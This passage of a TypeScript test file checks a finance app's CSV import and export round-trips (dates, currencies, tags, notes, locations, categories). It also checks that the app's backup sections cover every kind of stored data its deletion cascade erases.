      // and asserting only the year would not notice if it stopped being.
      expect(result[0].date.getFullYear()).toBe(2024);
      expect(result[0].date.getMonth()).toBe(5);
      expect(result[0].date.getDate()).toBe(15);
    });

    it('leaves a full ISO instant with its time rather than truncating it', async () => {
      // The date patterns are unanchored, so the YYYY-MM-DD one matches inside
      // this string too. The date-only check has to be anchored or it steals
      // the case and drops the time.
      const csvContent = 'Date,Description,Amount\n2024-06-15T10:30:00Z,Test,100';
      const file = new File([csvContent], 'test.csv', { type: 'text/csv' });

      const result = await service.importFromCSV(file);
      expect(result[0].date.getTime()).toBe(Date.parse('2024-06-15T10:30:00Z'));
    });

    it('should handle quoted values with commas', async () => {
      const csvContent = 'Date,Description,Amount\n2024-01-15,"Food, drinks, etc",100';
      const file = new File([csvContent], 'test.csv', { type: 'text/csv' });

      const result = await service.importFromCSV(file);
      expect(result.length).toBe(1);
      expect(result[0].description).toBe('Food, drinks, etc');
    });

    it('should handle debit/credit columns', async () => {
      const csvContent = 'Date,Description,Debit,Credit\n2024-01-15,Expense,50,\n2024-01-16,Income,,100';
      const file = new File([csvContent], 'test.csv', { type: 'text/csv' });

      const result = await service.importFromCSV(file);
      expect(result.length).toBe(2);
      // Service stores absolute values, type indicates direction
      expect(result[0].amount).toBe(50);
      expect(result[0].type).toBe('expense');
      expect(result[1].amount).toBe(100);
      expect(result[1].type).toBe('income');
    });

    it('should detect transaction type from amount', async () => {
      const csvContent = 'Date,Description,Amount\n2024-01-15,Income,100\n2024-01-16,Expense,-50';
      const file = new File([csvContent], 'test.csv', { type: 'text/csv' });

      const result = await service.importFromCSV(file);
      expect(result[0].type).toBe('income');
      expect(result[1].type).toBe('expense');
    });
  });

  describe('parseImportedData', () => {
    it('should convert raw transactions to DTOs', () => {
      const raw = [
        { description: 'Test', amount: 100, date: new Date(), type: 'expense' as const }
      ];

      const result = service.parseImportedData(raw, 'THB');
      expect(result.length).toBe(1);
      expect(result[0].type).toBe('expense');
      expect(result[0].amount).toBe(100);
      // A bank CSV row carries no currency, so it lands in the account's own
      // rather than a hardcoded USD.
      expect(result[0].currency).toBe('THB');
      expect(result[0].categoryId).toBe('other_expense');
    });

    it('round-trips the details a backup row carries', () => {
      const raw = [{
        description: 'Fruit',
        amount: 12.5,
        date: new Date(2026, 5, 1),
        type: 'expense' as const,
        currency: 'JPY',
        categoryId: 'food_groceries',
        note: 'weekly shop',
        tags: ['groceries', 'reimbursable'],
        location: { name: 'Aoyama Market', lat: 35.66, lng: 139.71 },
        isRecurring: false,
        period: 'monthly' as const,
      }];

      const result = service.parseImportedData(raw, 'USD');

      // Nothing the backup carried is flattened back to a default. Amount is
      // the one exception: re-import still corrects it to the currency's own
      // minor unit rather than writing the figure back as typed.
      expect(result[0].currency).toBe('JPY');
      expect(result[0].categoryId).toBe('food_groceries');
      expect(result[0].note).toBe('weekly shop');
      expect(result[0].tags).toEqual(['groceries', 'reimbursable']);
      expect(result[0].location).toEqual({ name: 'Aoyama Market', lat: 35.66, lng: 139.71 });
      expect(result[0].period).toBe('monthly');
      expect(result[0].amount).withContext('a legacy fractional yen row is written whole on re-import').toBe(13);
    });

    it('should use absolute value for amount', () => {
      const raw = [
        { description: 'Test', amount: -100, date: new Date() }
      ];

      const result = service.parseImportedData(raw, 'USD');
      expect(result[0].amount).toBe(100);
    });

    it('should infer type from amount if not provided', () => {
      const rawPositive = [{ description: 'Income', amount: 100, date: new Date() }];
      const rawNegative = [{ description: 'Expense', amount: -50, date: new Date() }];

      const resultPositive = service.parseImportedData(rawPositive, 'USD');
      const resultNegative = service.parseImportedData(rawNegative, 'USD');

      expect(resultPositive[0].type).toBe('income');
      expect(resultNegative[0].type).toBe('expense');
    });

    it('keeps an unlabelled row out of the account currency only when it has one', () => {
      const raw = [
        { description: 'Bank row', amount: 100, date: new Date() },
        { description: 'Backup row', amount: 100, date: new Date(), currency: 'JPY' }
      ];

      const result = service.parseImportedData(raw, 'THB');

      expect(result[0].currency).toBe('THB');
      expect(result[1].currency).toBe('JPY');
    });
  });

  describe('CSV currency round trip', () => {
    function csvFile(text: string): File {
      return new File([text], 'transactions.csv', { type: 'text/csv' });
    }

    // exportToCSV has always written a Currency column that parseCSV never
    // read, so the app could not re-import its own export: a THB dinner came
    // back as USD at the same numeric amount.
    it('reads the Currency column that exportToCSV writes', async () => {
      const text = 'Date,Type,Category,Amount,Currency\n2026-06-01,expense,Food,1200,THB\n';

      const result = await service.importFromCSV(csvFile(text));

      expect(result[0].currency).toBe('THB');
      expect(service.parseImportedData(result, 'USD')[0].currency).toBe('THB');
    });

    it('falls back to the account currency when the column is absent', async () => {
      const text = 'Date,Description,Amount\n2026-06-01,Coffee,4.50\n';

      const result = await service.importFromCSV(csvFile(text));

      expect(result[0].currency).toBeUndefined();
      expect(service.parseImportedData(result, 'THB')[0].currency).toBe('THB');
    });

    it('ignores a currency value that is not a real code', async () => {
      const text = 'Date,Description,Amount,Currency\n2026-06-01,Coffee,4.50,dollars\n';

      const result = await service.importFromCSV(csvFile(text));

      expect(result[0].currency).toBeUndefined();
      expect(service.parseImportedData(result, 'THB')[0].currency).toBe('THB');
    });
  });

  describe('CSV round trip', () => {
    function csvFile(text: string): File {
      return new File([text], 'transactions.csv', { type: 'text/csv' });
    }

    async function reimport(transactions: Parameters<ExportService['exportToCSV']>[0]) {
      const blob = service.exportToCSV(transactions);
      return service.importFromCSV(csvFile(await blob.text()));
    }

    it('round-trips a description holding a comma, a quote, a newline and a leading equals', async () => {
      const description = '=SUM(A1,A2) "net", after\ndiscount';

      const result = await reimport([createTransaction({ description })]);

      expect(result.length).toBe(1);
      expect(result[0].description).toBe(description);
    });

    it('reads a category the account no longer has back onto its type\'s catch-all', async () => {
      // The exported word is the reader's own, which no shipped category is
      // named, so the exact-name probe refuses it and the row is counted.
      const result = await reimport([createTransaction({ categoryId: 'gone' })]);

      expect(result[0].category).toBe('不明');
      expect(result[0].categoryId).toBeUndefined();
      expect(service.parseImportedData(result, 'USD')[0].categoryId).toBe('other_expense');
    });

    it('round-trips a description that begins with an apostrophe', async () => {
      const result = await reimport([createTransaction({ description: "'til payday" })]);

      expect(result[0].description).toBe("'til payday");
    });

    it('reads a file whose rows end with CRLF', async () => {
      const text = 'Date,Description,Amount\r\n2026-06-01,Coffee,4.50\r\n';

      const result = await service.importFromCSV(csvFile(text));

      expect(result.length).toBe(1);
      expect(result[0].description).toBe('Coffee');
    });

    it('reads the Period and Recurring columns that exportToCSV writes', async () => {
      const result = await reimport([createTransaction({
        period: 'monthly',
        isRecurring: true
      })]);

      expect(result[0].period).toBe('monthly');
      expect(result[0].isRecurring).toBeTrue();
      expect(service.parseImportedData(result, 'USD')[0].period).toBe('monthly');
    });

    it('reads back the Note, Tags and Location columns that exportToCSV writes', async () => {
      const result = await reimport([createTransaction({
        note: 'client dinner',
        tags: ['work', 'tax 2026'],
        location: { name: 'Berlin Mitte', lat: 52.52, lng: 13.4 }
      })]);

      expect(result[0].note).toBe('client dinner');
      expect(result[0].tags).toEqual(['work', 'tax 2026']);
      // The export writes the name only, so the name is all that may come
      // back — a coordinate the file never carried must not be invented.
      expect(result[0].location).toEqual({ name: 'Berlin Mitte' });

      const dto = service.parseImportedData(result, 'USD')[0];
      expect(dto.note).toBe('client dinner');
      expect(dto.tags).toEqual(['work', 'tax 2026']);
      expect(dto.location).toEqual({ name: 'Berlin Mitte' });
    });

    it('round-trips a tag containing a comma', async () => {
      // The escaper quotes the joined cell; only the '; ' join separates tags.
      const result = await reimport([createTransaction({ tags: ['a,b', 'c'] })]);

      expect(result[0].tags).toEqual(['a,b', 'c']);
    });

    it("a tag containing '; ' survives export and import as one tag", async () => {
      const result = await reimport([createTransaction({ tags: ['a; b', 'c'] })]);

      expect(result[0].tags).toEqual(['a; b', 'c']);
    });

    it('a tag spelled as a JSON array survives export and import as one tag', async () => {
      const result = await reimport([createTransaction({ tags: ['["x","y"]'] })]);

      expect(result[0].tags).toEqual(['["x","y"]']);
    });

    it('a file in the previous format keeps its tags', async () => {
      const text = 'Date,Description,Amount,Tags\n2026-06-01,Coffee,4.50,x; y\n';

      const result = await service.importFromCSV(csvFile(text));

      expect(result[0].tags).toEqual(['x', 'y']);
    });

    it('normalizes the tags a hand-edited file spells twice', async () => {
      // The card keys its chips by tag value and the filter only ever looks
      // for the normalized spelling, so two casings of one tag would show as
      // two chips and store a row the filter cannot find.
      const text = 'Date,Description,Amount,Tags\n2026-06-01,Coffee,4.50,Coffee; coffee\n';

      const result = await service.importFromCSV(csvFile(text));

      expect(result[0].tags).toEqual(['coffee']);
    });

    it('leaves note, tags and location unset when the file has no such columns', async () => {
      const text = 'Date,Description,Amount\n2026-06-01,Coffee,4.50\n';

      const result = await service.importFromCSV(csvFile(text));

      expect('note' in result[0]).toBeFalse();
      expect('tags' in result[0]).toBeFalse();
      expect('location' in result[0]).toBeFalse();
    });

    it('leaves note, tags and location unset on empty cells', async () => {
      const text = 'Date,Description,Amount,Note,Tags,Location\n'
        + '2026-06-01,Coffee,4.50,, ,  \n';

      const result = await service.importFromCSV(csvFile(text));

      // An empty Location cell must produce no key at all: `{ name: '' }`
      // would pass the Firestore rules while meaning nothing.
      expect('note' in result[0]).toBeFalse();
      expect('tags' in result[0]).toBeFalse();
      expect('location' in result[0]).toBeFalse();
    });

    it('imports a file written before the Period column existed', async () => {
      const text = 'Date,Type,Category,Description,Amount,Currency,Amount (Base),Note,Tags,Location\n'
        + '2026-06-01,expense,Food,Coffee,4.50,USD,4.50,,,\n';

      const result = await service.importFromCSV(csvFile(text));

      expect(result.length).toBe(1);
      expect(result[0].description).toBe('Coffee');
      expect(result[0].period).toBeUndefined();
    });

    it('drops a period value the app does not know', async () => {
      const text = 'Date,Description,Amount,Period\n2026-06-01,Coffee,4.50,quarterly\n';

      const result = await service.importFromCSV(csvFile(text));

      expect(result[0].period).toBeUndefined();
      expect(service.parseImportedData(result, 'USD')[0].period).toBeUndefined();
    });

    it('ignores a Statement Period column a bank CSV carries', async () => {
      // findColumn matches by substring, so a bank's own Period column lands
      // on ours. Validation is what keeps that harmless.
      const text = 'Date,Description,Amount,Statement Period\n2026-06-01,Coffee,4.50,2024-01 to 2024-02\n';

      const result = await service.importFromCSV(csvFile(text));

      expect(result.length).toBe(1);
      expect(result[0].period).toBeUndefined();
    });

    it("export then import restores every row's category", async () => {
      const result = await reimport([
        createTransaction({ type: 'expense' }),
        createTransaction({ type: 'income' }),
      ]);

      const expenseRow = result.find(r => r.type === 'expense');
      const incomeRow = result.find(r => r.type === 'income');
      // createTransaction's own defaults: 'food_restaurants' for expense,
      // 'employment_salary' for income — both real entries in the
      // createCategoryHierarchy fixture this suite's CategoryService holds.
      expect(expenseRow?.categoryId).toBe('food_restaurants');
      expect(incomeRow?.categoryId).toBe('employment_salary');
    });

    it('a file without a Category column imports as before', async () => {
      const text = 'Date,Description,Amount\n2026-06-01,Coffee,4.50\n';

      const result = await service.importFromCSV(csvFile(text));

      expect(result[0].category).toBeUndefined();
      expect(result[0].categoryId).toBeUndefined();
    });

    it("parseImportedData hands the DTO the file's category, and an unmatched row its type's catch-all", async () => {
      const text = 'Date,Type,Category,Amount\n'
        + '2026-06-01,expense,Restaurants,12\n'
        + '2026-06-02,expense,Nonexistent,8\n';

      const result = await service.importFromCSV(csvFile(text));
      const dtos = service.parseImportedData(result, 'USD');

      expect(dtos[0].categoryId).toBe('food_restaurants');
      expect(dtos[1].categoryId).toBe('other_expense');
    });
  });

  describe('downloadBlob', () => {
    it('should create download link', () => {
      const blob = new Blob(['test'], { type: 'text/plain' });

      // Spy on document methods
      const createElementSpy = spyOn(document, 'createElement').and.callThrough();
      const appendChildSpy = spyOn(document.body, 'appendChild').and.callThrough();
      const removeChildSpy = spyOn(document.body, 'removeChild').and.callThrough();

      service.downloadBlob(blob, 'test.txt');

      expect(createElementSpy).toHaveBeenCalledWith('a');
      expect(appendChildSpy).toHaveBeenCalled();
      expect(removeChildSpy).toHaveBeenCalled();
    });
  });
});

/**
 * The backup against the deletion cascade.
 *
 * `stored-data.service.spec.ts` already fails the build when a cascade step is
 * neither catalogued nor excused. Nothing did the same between the cascade and
 * the backup, which is exactly how the file came to cover six of the fourteen
 * stored kinds while the deletion dialog offered it as a full one.
 */
describe('the backup and the deletion cascade', () => {
  const steps = new Set<string>(DELETION_STEPS);
  const storedKinds = DELETION_STEPS.filter(step => !(step in NOT_A_RECORD_KIND));

  it('gives every stored kind either a section or a stated reason for not having one', () => {
    const sections = new Set<string>(BACKUP_SECTIONS);
    const orphaned = storedKinds.filter(
      step => !sections.has(step) && !(step in NOT_IN_BACKUP)
    );

    expect(orphaned)
      .withContext(
        `Add these to BACKUP_SECTIONS, or to NOT_IN_BACKUP with a reason: ${orphaned.join(', ')}`
      )
      .toEqual([]);
  });

  it('does not both carry a kind and excuse it', () => {
    const both = BACKUP_SECTIONS.filter(section => section in NOT_IN_BACKUP);

    expect(both).toEqual([]);
  });

  it('excuses only kinds the cascade actually erases', () => {
    const unknown = Object.keys(NOT_IN_BACKUP).filter(step => !steps.has(step));

    expect(unknown).toEqual([]);
  });

  it('gives every excused kind a non-empty reason', () => {
    for (const [step, reason] of Object.entries(NOT_IN_BACKUP)) {
      expect(reason.trim().length)
        .withContext(`${step} needs a reason`)
        .toBeGreaterThan(0);
    }
  });

  it('carries no section the cascade does not erase', () => {
    // A section nothing removes is a section that is not a stored kind, which
    // means the file is carrying something it has no account of.
    const unknown = BACKUP_SECTIONS.filter(section => !steps.has(section));

    expect(unknown).toEqual([]);
  });

  it('lists each section once', () => {
    expect(new Set<string>(BACKUP_SECTIONS).size).toBe(BACKUP_SECTIONS.length);
  });

  it('covers eleven of the fourteen stored kinds at 1.5', () => {
    // The arithmetic behind the dialogs: fourteen kinds erased, eleven in the
    // file, three named exclusions. A change to any of the three numbers is a
    // change the deletion warning has to say out loud.
    expect(storedKinds.length).toBe(14);
    expect(BACKUP_SECTIONS.length).toBe(11);
    expect(Object.keys(NOT_IN_BACKUP).length).toBe(3);
  });
});
